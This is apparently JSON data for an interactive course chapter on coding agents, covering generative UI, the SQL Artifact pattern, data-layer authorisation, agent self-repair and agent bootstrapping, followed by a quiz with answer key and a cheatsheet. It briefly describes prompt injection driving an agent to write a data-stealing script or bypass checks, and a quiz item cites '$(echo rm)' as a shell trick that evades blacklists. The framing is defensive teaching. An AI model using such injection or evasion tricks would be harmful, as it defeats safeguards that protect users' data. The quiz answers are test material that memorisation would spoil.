     "problem": "Should a 3D object be written as code or generated by a text/image-to-3D model?"
    },
    {
     "title": "Code as universal glue",
     "short": "Adapter",
     "tag": "TECHNIQUE",
     "body": [
      "Machine-to-machine: external services often lack SDKs, have missing docs, nonstandard responses and drifting fields. The Agent reads the docs or a few real responses and generates the adapter on demand: HTTP client, auth headers, response parsing, mapping to the downstream data model.",
      "For systems with no API at all, the Agent operates the GUI via Computer Use (Chapter 6), then turns the successful action sequence into a reusable RPA tool, so next time it just runs the code. RPA is the system adapter taken to its extreme. Data formats never stand still, so generating parsers from samples beats hand-maintaining them."
     ],
     "active": [
      "logs",
      "e_logs",
      "gen"
     ],
     "badges": {
      "logs": "new field"
     },
     "problem": "External services lack SDKs and docs, some systems have no API at all, and data formats keep drifting."
    },
    {
     "title": "Adaptive log parsing loop",
     "short": "Self-repair",
     "tag": "SOLUTION",
     "body": [
      "Agent trajectories can have hundreds of steps and hundreds of thousands of characters, with tool output formats that evolve. When the frontend meets an unparseable format, it does not show an error; it reports the raw sample and the error to the Agent.",
      "The Agent generates frontend parsing code, which is tested automatically in a virtual browser while a Vision LLM assesses the visualisation. If both pass, it ships as a hot update. Experiment 5-10 automates the whole chain: detect → report → generate → test → deploy."
     ],
     "active": [
      "gen",
      "e_test",
      "test",
      "e_deploy",
      "deploy",
      "e_retry"
     ],
     "badges": {
      "deploy": "hot update"
     },
     "problem": "Evolving tool output formats break the trajectory viewer, and hand-maintaining parsers can't keep up."
    },
    {
     "title": "Automated production log diagnosis",
     "short": "Diagnosis",
     "tag": "EXAMPLE",
     "body": [
      "Root causes hide in cross-module interactions, are costly to reproduce, and recur without regression tests. The Agent reads trajectories plus architecture docs and PRDs, checks whether execution matched expectations and pinpoints modules.",
      "Example: trajectory_001, the user cancels order #12345, the tool returns 'ERROR: no insurance', and the Agent never explains why. Report: P1, module cancellation_handler, suggest explaining the reason and offering insurance. It generates test_cancel_no_insurance (replays rounds 3-5, asserts 'insurance' in the reply and no raw 'ERROR'), then opens a GitHub issue via MCP. Diagnosis drops from hours to minutes."
     ],
     "code": "def test_cancel_no_insurance():\n    \"\"\"Trajectory #001, Round 3-5\"\"\"\n    resp = agent.run(\"Cancel Order #12345\")\n    assert \"insurance\" in resp.text\n    assert \"ERROR\" not in resp.text",
     "active": [
      "gen",
      "test"
     ],
     "badges": {
      "gen": "P1 report"
     },
     "problem": "Root causes hide in cross-module interactions, are costly to reproduce and recur without regression tests."
    },
    {
     "title": "Recap: presentation and interfaces",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "Content presentation: code makes slides, videos and parts precisely controllable; a Proposer-Reviewer loop with a vision model closes the rendering blind spot. Choose code vs. generative models by intrinsic complexity and precision requirements.",
      "System interfaces: code is glue generated wherever a gap appears. That covers APIs, evolving log formats and even GUI-only systems via RPA. Remember the thought question: when a format change is really a bug, adapting silently can hide it."
     ],
     "active": [
      "prop",
      "rev",
      "gen",
      "test",
      "deploy"
     ],
     "pst": [
      [
       "GUIs need eyes and a pointer",
       "Documents as code (Slidev, Blender API)"
      ],
      [
       "Agent can't see its rendered slides",
       "Proposer writes, Reviewer renders + judges"
      ],
      [
       "Vague feedback, endless loops",
       "Structured fixes + explicit stop rules"
      ],
      [
       "Screenshots overflow one context",
       "Separate maker and verifier"
      ],
      [
       "Video frames flood the context",
       "Coarse-to-fine vision sub-agent"
      ],
      [
       "Code or generative model for 3D?",
       "Decide by complexity and precision"
      ],
      [
       "No SDKs, drifting formats",
       "Generate adapters and parsers on demand"
      ],
      [
       "Logs too slow to diagnose by hand",
       "Agent diagnoses, writes test, files issue"
      ]
     ]
    }
   ],
   "pst": true
  },
  {
   "id": "5.2c",
   "title": "Generative UI & Agent Bootstrapping",
   "subtitle": "Agents build interfaces on the fly, and can even build the next Agent from their own code.",
   "minutes": 16,
   "level": "Advanced",
   "pages": "186-194",
   "stats": [
    {
     "icon": "message-square",
     "label": "TEXT Q&A ROUNDS",
     "value": "10"
    },
    {
     "icon": "list-checks",
     "label": "FORM SUBMITS",
     "value": "1"
    },
    {
     "icon": "database",
     "label": "ERP QUESTIONS",
     "value": "10"
    },
    {
     "icon": "settings",
     "label": "DOCTOR ISSUE TYPES",
     "value": "3"
    }
   ],
   "learn": [
    "Why declarative UI protocols like A2UI are safer than raw generated HTML/JS (and how AG-UI differs)",
    "Using HTML deliverables and dynamic forms instead of Markdown reports and text Q&A",
    "The SQL Artifact pattern: data flows from the DB to the UI without passing through the LLM",
    "Why dynamic software must move the trust boundary down to the data layer",
    "OpenClaw doctor and how to make an Agent write an Agent by copying and modifying a reference"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "agent",
      "label": "Agent",
      "sub": "generates code / specs",
      "icon": "bot",
      "kind": "llm",
      "x": 150,
      "y": 280
     },
     {
      "id": "a2ui",
      "label": "A2UI\nManifest",
      "sub": "JSON, no code",
      "icon": "file-text",
      "kind": "context",
      "shape": "doc",
      "x": 400,
      "y": 110,
      "at": 2
     },
     {
      "id": "client",
      "label": "Client\nCatalog",
      "sub": "Card · Button · Table",
      "icon": "layers",
      "kind": "env",
      "x": 650,
      "y": 110,
      "at": 2
     },
     {
      "id": "sql",
      "label": "SQL Artifact",
      "sub": "SELECT only",
      "icon": "code",
      "kind": "tool",
      "x": 400,
      "y": 280,
      "at": 6
     },
     {
      "id": "db",
      "label": "Database",
      "sub": "read-only creds",
      "icon": "database",
      "kind": "data",
      "shape": "cyl",
      "x": 650,
      "y": 280,
      "at": 6
     },
     {
      "id": "ui",
      "label": "Frontend",
      "sub": "table + chart",
      "icon": "bar-chart-3",
      "kind": "user",
      "x": 860,
      "y": 280,
      "at": 6
     },
     {
      "id": "dl",
      "label": "Data-layer\nAuthZ",
      "sub": "RLS · access context",
      "icon": "shield",
      "kind": "warn",
      "x": 650,
      "y": 450,
      "at": 8
     },
     {
      "id": "child",
      "label": "New Agent",
      "sub": "copy + modify",
      "icon": "sparkles",
      "kind": "llm",
      "x": 400,
      "y": 450,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_a2ui",
      "from": "agent",
      "to": "a2ui",
      "label": "describe",
      "at": 2
     },
     {
      "id": "e_client",
      "from": "a2ui",
      "to": "client",
      "label": "render safely",
      "at": 2
     },
     {
      "id": "e_sql",
      "from": "agent",
      "to": "sql",
      "label": "write query",
      "at": 6
     },
     {
      "id": "e_db",
      "from": "sql",
      "to": "db",
      "label": "execute",
      "at": 6
     },
     {
      "id": "e_ui",
      "from": "db",
      "to": "ui",
      "label": "rows",
      "at": 6
     },
     {
      "id": "e_dl",
      "from": "db",
      "to": "dl",
      "label": "every read/write",
      "at": 8
     },
     {
      "id": "e_child",
      "from": "agent",
      "to": "child",
      "label": "bootstrap",
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_bypass",
      "label": "DATA PATH BYPASSES LLM",
      "x": 320,
      "y": 210,
      "w": 620,
      "h": 140,
      "at": 6
     }
    ]
   },
   "steps": [
    {
     "title": "Plain text is a narrow channel",
     "short": "Problem",
     "tag": "PROBLEM",
     "body": [
      "Text is linear and one-dimensional. Collecting structured info takes many turns, complex relationships are hard to express, and choosing from a text list is less intuitive than a visual interface.",
      "Generative UI: the Agent dynamically generates forms, interactive charts and even complete web apps, turning static dialogue into rich multimodal interaction."
     ],
     "active": [
      "agent"
     ]
    },
    {
     "title": "A2UI: order from the menu",
     "short": "A2UI",
     "tag": "SOLUTION",
     "body": [
      "Letting the client execute Agent-generated HTML/JS is risky. Prompt injection (the cause) can lead the Agent to write a script that steals data. The browser-side effect resembles XSS, but the attack as a whole should not simply be labelled XSS.",
      "Declarative protocols like A2UI (Agent-to-User Interface): the Agent outputs only a JSON UI manifest ('a table, 3 rows × 2 columns, titled Sales Data') and the client renders it with its own predefined safe components. Like a restaurant menu, the customer orders listed dishes but cannot enter the kitchen."
     ],
     "active": [
      "agent",
      "e_a2ui",
      "a2ui",
      "e_client",
      "client"
     ],
     "badges": {
      "client": "catalog only"
     },
     "problem": "Letting the client run Agent-generated HTML/JS lets an injected Agent write a data-stealing script."
    },
    {
     "title": "Security-first catalogs; AG-UI differs",
     "short": "Protocols",
     "tag": "TECHNIQUE",
     "body": [
      "The client keeps a trusted component catalog (Card, Button, TextField, Table). If catalog and renderer are enforced, the Agent cannot inject arbitrary code. These protocols also support cross-platform rendering (React, Flutter, native) and incremental generation (streamed JSONL rendered as it arrives).",
      "AG-UI (Agent-User Interaction, from CopilotKit) is not a UI description language. It is an event and transport protocol that streams messages, tool calls and state patches to the frontend, and can carry A2UI payloads. The two are complementary. Declarative suits standard forms, tables and cards; custom visualisations or games are better served by direct code generation."
     ],
     "active": [
      "a2ui",
      "client"
     ],
     "problem": "What keeps a declarative UI safe across platforms, and how does it relate to AG-UI?"
    },
    {
     "title": "Deliver HTML, not Markdown",
     "short": "HTML",
     "tag": "EXAMPLE",
     "body": [
      "HTML deliverables offer interactive demonstrations, better data visualisation (browse, filter, drill down) and continuous improvement throughout the task instead of a static report at the end.",
      "The author keeps an interactive website per research project, updated by the Agent as experiments progress. It provides experiment data traceability (every prompt and raw LLM response), training-metric monitoring of internal health metrics (train/val loss, gradient norm, learning rate, perplexity, and in RL reward, KL divergence, policy entropy), which often surface problems earlier than accuracy, and a demonstration of how the system works."
     ],
     "active": [
      "agent",
      "client"
     ],
     "badges": {
      "agent": "living site"
     },
     "problem": "A static Markdown report at the end of a task can't be explored, filtered or followed as work progresses."
    },
    {
     "title": "Clarify intent with dynamic forms",
     "short": "Forms",
     "tag": "EXAMPLE",
     "body": [
      "Text clarification (e.g. OpenAI Deep Research) spends one turn per question, so ten points need ten rounds, and it handles dependencies poorly (the destination constrains transport options). Instead the Agent generates an HTML form with text boxes, dropdowns, checkboxes and date pickers, plus JS cascading logic.",
      "Experiment 5-12: 'I want to book a flight to Beijing' → departure city, departure date, trip type (one-way / round trip) and a return date that appears only for round trip. One submission returns JSON, and the Agent calls search_flights with complete parameters."
     ],
     "code": "{\"from\": \"Shanghai\",\n \"depart\": \"2025-08-15\",\n \"type\": \"Round Trip\",\n \"return\": \"2025-08-22\"}",
     "stats": [
      "10",
      "1",
      null,
      null
     ],
     "active": [
      "agent",
      "e_a2ui",
      "a2ui"
     ],
     "badges": {
      "a2ui": "<form>"
     },
     "problem": "Text clarification spends one turn per question and handles dependent answers poorly."
    },
    {
     "title": "SQL: the Artifact pattern",
     "short": "Artifact",
     "tag": "SOLUTION",
     "body": [
      "Should the Agent run the query and describe the result? A large table returns thousands of rows, and having the LLM read and restate 5,000 rows burns tokens and time, and LLMs are error-prone at transcribing data. Instead the Agent emits the SQL as a standalone executable artifact; the system runs it and renders a table. A second artifact (bar chart code) can consume the results: DB → frontend → visualisation, bypassing the LLM entirely.",
      "Safety still applies: read-only credentials, parse and allow only approved SELECT (no DDL, DML or multi-statement queries), server-side bound parameters, and limits on time, rows, tables and date ranges. Visualisation code runs in a network- and file-isolated sandbox."
     ],
     "code": "build_artifact(type=\"sql\",\n  code=\"SELECT dept, COUNT(*) AS cnt\n        FROM employees GROUP BY dept\")\nbuild_artifact(type=\"chart\", code=\"bar(data)\")",
     "key": "The LLM writes the code but never sits on the data path.",
     "active": [
      "agent",
      "e_sql",
      "sql",
      "e_db",
      "db",
      "e_ui",
      "ui"
     ],
     "badges": {
      "ui": "R&D 42 · Mkt 28"
     },
     "problem": "Having the LLM read and restate 5,000 rows burns tokens and introduces transcription errors."
    },
    {
     "title": "Dynamically generated software",
     "short": "Dyn. app",
     "tag": "EXAMPLE",
     "body": [
      "Experiment 5-13: an ERP Agent over PostgreSQL employee and salary tables answers 10 questions, from average tenure to detecting unpaid wages. Anthropic's 'Imagine with Claude' shows the frontier: software generated from nothing in real time, evolving as the user interacts. It is costly and slow, better as a demo than for production.",
      "Pragmatic route: semi-custom. Keep a stable base app and let users say 'make the button blue' or 'switch to a more readable font'; the Agent edits frontend code and HMR (Hot Module Replacement) applies it without a full reload. Experiment 5-14 does this on React + FastAPI with hot reload."
     ],
     "active": [
      "agent",
      "ui"
     ],
     "badges": {
      "ui": "HMR"
     },
     "problem": "Can an Agent generate whole applications, and is that practical for production?"
    },
    {
     "title": "Move the trust boundary to the data layer",
     "short": "Data AuthZ",
     "tag": "PITFALL",
     "body": [
      "In dynamic software, authorisation code in the application layer can be rewritten at any time. Generated code may omit a check, expose a hidden field or bypass a check via another path, whether by ordinary error or by prompt injection. The goal is not 'AI writes every check correctly' but 'constraints cannot be bypassed even when the AI writes wrong code'.",
      "Enforce rules in a stable, human-reviewed data layer: row-level security per tenant, constraints and validators, controlled views and stored procedures, and a trusted runtime binding an access context (user, tenant, role, Agent identity) to every read and write. Generated code gets only the scoped identity and no privileged credential. Experiment 5-15: skipping a hiring-state transition, writing an out-of-range salary or reading across tenants is rejected."
     ],
     "active": [
      "db",
      "e_dl",
      "dl"
     ],
     "badges": {
      "dl": "REJECTED"
     },
     "problem": "Generated code can omit an authorisation check or bypass it through another path."
    },
    {
     "title": "Self-repair: OpenClaw doctor",
     "short": "doctor",
     "tag": "EXAMPLE",
     "body": [
      "Bootstrapping requires self-repair. doctor detects configuration anomalies (expired OAuth tokens, legacy formats, port conflicts), state issues (stale session lock files, missing plugin dependencies) and service health issues (gateway down, missing sandbox images). Safe fixes run automatically; risky ones (service restarts, forced overwrites) need user confirmation.",
      "Do not overstate it: high-frequency problems are handled by deterministic checks like an ops script; an LLM covers the long tail by reading logs and configs to infer root causes. What makes it 'Agent repairing Agent' is that it works on its own runtime."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "doctor --fix"
     },
     "problem": "Before an Agent can build Agents, it must be able to keep its own runtime healthy."
    },
    {
     "title": "An Agent that writes Agents",
     "short": "Bootstrap",
     "tag": "SOLUTION",
     "body": [
      "Code models writing Agents from scratch show four flaws: ad hoc context management (plain-text trajectories, no KV-cache-friendly structure, tool-loop bugs), non-standard tool design (vague descriptions, no boundaries or examples), outdated technology choices (old models and APIs from training data; fix with a SOTA knowledge base or search) and disconnection from the ecosystem (deprecated libraries).",
      "Fix: copy a validated reference implementation (even its own code) and make targeted edits. Change the system prompt (airline → e-commerce refund rules), swap tools (cancel_order → refund_order), and keep the agent loop, message format and KV optimisation. This is replication with mutation, but directed, unlike DNA's 3.7 billion years of blind trial and error."
     ],
     "code": "cp -r reference/ new_agent/     # keep loop + message format\nedit system_prompt.md            # e-commerce refund rules\nadd  tools/refund.py\nbash python agent.py             # send test messages",
     "active": [
      "agent",
      "e_child",
      "child"
     ],
     "badges": {
      "child": "inherits best practice"
     },
     "problem": "Code models writing Agents from scratch may produce ad hoc context, vague tools and outdated tech."
    },
    {
     "title": "Recap: code is the meta-capability",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "Generative UI replaces text with manifests, forms, HTML deliverables and SQL artifacts. Keep the LLM off the data path and keep authorisation in a data layer that generated code cannot rewrite.",
      "Bootstrapping closes the six directions: code repairs the Agent's own runtime and creates new Agents from verified examples. Code is both a way to get tasks done and a mechanism for accumulating knowledge, creating tools and improving itself."
     ],
     "active": [
      "agent",
      "a2ui",
      "client",
      "sql",
      "db",
      "ui",
      "dl",
      "child"
     ],
     "pst": [
      [
       "Plain text is linear and slow",
       "Generative UI"
      ],
      [
       "Generated HTML/JS can steal data",
       "A2UI manifest + trusted catalog"
      ],
      [
       "Static reports can't be explored",
       "Living HTML deliverables"
      ],
      [
       "One question per turn",
       "Dynamic forms with cascading logic"
      ],
      [
       "LLM restating thousands of rows",
       "SQL Artifact: LLM off the data path"
      ],
      [
       "Generated code skips auth checks",
       "Enforce rules in the data layer"
      ],
      [
       "Agent runtime breaks",
       "doctor: deterministic checks + LLM"
      ],
      [
       "Agents written from scratch are weak",
       "Copy a reference, make targeted edits"
      ]
     ]
    }
   ],
   "pst": true
  }
 ],
 "practice": {
  "quiz": [
   {
    "q": "According to the chapter, what sits at the core of a general-purpose Agent for open-ended tasks?",
    "options": [
     "A Coding Agent plus a file system",
     "A large vector database for memory",
     "A Computer Use agent driving a browser",
     "A hierarchy of multi-agent planners"
    ],
    "answer": 0,
    "why": "From Manus to OpenClaw, successful open-ended Agents pair a Coding Agent with a file system that holds code, data, memory and intermediate results."
   },
   {
    "q": "Why does OpenClaw store long-term memory in Markdown files like MEMORY.md rather than a vector database?",
    "options": [
     "It saves GPU memory on the inference server",
     "It is human-editable, ordered, and Git-versioned",
     "Markdown files are faster to embed and index",
     "Vector databases cannot store user preferences at all"
    ],
    "answer": 1,
    "why": "Plain Markdown is human-editable, avoids the temporal confusion of semantic retrieval, and supports version control and rollback via Git."
   },
   {
    "q": "In the goal-clarity × verification matrix, optimising 'code quality' with a linter alone falls in which quadrant?",
    "options": [
     "Sweet spot",
     "Hard to start",
     "Efficiently going off track",
     "Throughput-limited"
    ],
    "answer": 2,
    "why": "Automated verification paired with a vague goal lets the system run efficiently in the wrong direction."
   },
   {
    "q": "A tool call fails with 'invalid arguments'. What should a production Harness do?",
    "options": [
     "Terminate the session and report a failure",
     "Retry the same call with exponential backoff",
     "Switch to another model vendor immediately",
     "Feed a structured error back to the model"
    ],
    "answer": 3,
    "why": "Non-retryable errors repeat no matter how often they are retried. Tool-layer errors become model input so the model can self-correct."
   },
   {
    "q": "Where did Claude Code's compaction circuit-breaker threshold of 3 consecutive failures come from?",
    "options": [
     "Inflection point in production session data",
     "Vendor rate-limit documentation for the API",
     "A theoretical bound derived from queueing math",
     "User surveys about acceptable retry delays"
    ],
    "answer": 0,
    "why": "One session failed over 3,000 times in a row and futile retries wasted about 250,000 API calls/day. Data showed most failures recover before 3 tries."
   },
   {
    "q": "Which file-editing scheme does Claude Code use?",
    "options": [
     "Vim-like editing commands issued by the model",
     "Diff output applied by a separate apply model",
     "Exact old-string to new-string replacement",
     "Targeting edits by explicit line-number ranges"
    ],
    "answer": 2,
    "why": "Claude Code uses predictable find-and-replace: it succeeds only if old_str exists and is unique."
   },
   {
    "q": "Why does a keyword blacklist fail to secure shell commands?",
    "options": [
     "Sandboxes already block every dangerous command",
     "It is far too slow to check every command in real time",
     "Blacklists cannot be updated after deployment",
     "Shell composition like $(echo rm) evades static rules"
    ],
    "answer": 3,
    "why": "Pipes, subshells and variable expansion create a combinatorial explosion; only semantic parsing of what a command does catches hidden dangerous operations."
   },
   {
    "q": "In the τ-bench cancel_reservation design, what is the role of the expected_* parameters?",
    "options": [
     "They set the current server time used for policy checks",
     "A checklist; the server decides from DB ground truth",
     "They decide whether the cancellation is allowed",
     "They replace the server's own database lookup step"
    ],
    "answer": 1,
    "why": "expected_* values are self-reported claims logged for mismatches. All policy facts come from the database and the server clock."
   },
   {
    "q": "What is the main advantage of splitting PPT generation into Proposer and Reviewer agents?",
    "options": [
     "Lower per-token model cost across both agents",
     "It removes the need for any stop conditions in the loop",
     "One model can both write and judge each slide",
     "Context management: each agent sees only what it needs"
    ],
    "answer": 3,
    "why": "A single agent would accumulate dozens of pages of screenshots per round and blow the context limit."
   },
   {
    "q": "In the SQL Artifact pattern, what does the LLM NOT do?",
    "options": [
     "Write the SQL query for the data",
     "Understand what the user is asking",
     "Read and restate the returned rows",
     "Write the chart visualisation code"
    ],
    "answer": 2,
    "why": "Data flows DB → frontend → visualisation directly. The LLM writes code but never sits on the data path."
   }
  ],
  "thought": [
   "Code execution brings vulnerabilities, infinite loops and resource exhaustion; sandboxing mitigates this but limits network and file access. How do you find the optimal balance between security and capability?",
   "Every Agent-bootstrapping iteration may introduce new biases or errors. Will they accumulate across generations, and how can degradation be prevented?",
   "An adaptive log parser follows format evolution. If a format change is actually a bug, adaptation may hide it. How should the Agent tell 'a change that requires adaptation' from 'an anomaly that requires reporting'?",
   "If the Reviewer's aesthetic preferences differ from the target user's (e.g. it finds a dense slide fine, the user finds it crowded), the loop may converge on the wrong local optimum. How can user-preference feedback enter the Reviewer loop?",
   "As experience gets distilled into system-prompt rules, the rule set keeps growing. How would you garbage-collect redundant or outdated rules, and why is one successful code modification not yet continuous evolution in Chapter 9's sense?",
   "'Teams friendly to remote work are often friendly to AI Agents.' How AI-ready is your team's knowledge documentation, and what is the biggest obstacle?",
   "How would you design a production security strategy that must handle all four elements at once: private data, untrusted content, external communication and persistent memory?",
   "Compare 'the Agent generates code, the system executes it' (Artifact pattern) with the Agent answering directly. What are the pros and cons, and how do you secure against destructive SQL or vulnerable HTML?",
   "What are the advantages and limitations of 'code as rules' (checks against authoritative database records, plus checklist parameters) compared with rules in natural language?"
  ]
 },
 "cheatsheet": [
  {
   "term": "General Agent = Coding Agent + File System",
   "def": "For open-ended tasks, code is the cheapest way to create capabilities at runtime, and files hold memory, artifacts and experience."
  },
  {
   "term": "Seven core tools",
   "def": "Code Interpreter, Bash, Read, Write, Edit, Glob, Grep: a minimal toolbox covering perception and execution."
  },
  {
   "term": "Done = tests pass",
   "def": "Not 'code written'. Let verification decide when to stop; the test-fix inner loop averages 2-3 rounds."
  },
  {
   "term": "Harness for coding",
   "def": "Acceptance baseline, execution boundary, feedback signals, rollback. Constraints over guidance; constrain the process, not just the outcome."
  },
  {
   "term": "Classify, then count",
   "def": "Retry only retryable errors (backoff + jitter); fingerprint tool+args to catch loops; add idle watchdogs for silent stalls."
  },
  {
   "term": "Recovery ladder",
   "def": "Silent retry → degrade and continue → surface to user. Withhold intermediate errors; every path needs a ceiling (e.g. 3 failures)."
  },
  {
   "term": "Neutral trajectory",
   "def": "Split reasoning into portable text + non-portable credential; tool calls keep name + args, so another vendor can finish the job."
  },
  {
   "term": "Context hygiene",
   "def": "Line ranges with line numbers, head/tail truncation, status bar appended at the end, persistent shell, lint on write."
  },
  {
   "term": "Lethal Triad (+1)",
   "def": "Private data + untrusted content + external comms = attack loop. Persistent memory amplifies it. Defend with no-egress sandboxes and semantic command parsing."
  },
  {
   "term": "Three-tier rule safeguard",
   "def": "Prompt rules explain, checklist parameters guide, server-side validation on database ground truth decides."
  },
  {
   "term": "Proposer-Reviewer",
   "def": "Maker writes code, verifier renders and judges with a Vision LLM; stop on quality or max rounds; split agents to keep context small."
  },
  {
   "term": "Keep LLM off the data path",
   "def": "Artifact pattern for SQL/charts, A2UI manifests for UI, and authorisation in the data layer that generated code cannot bypass."
  }
 ]
});
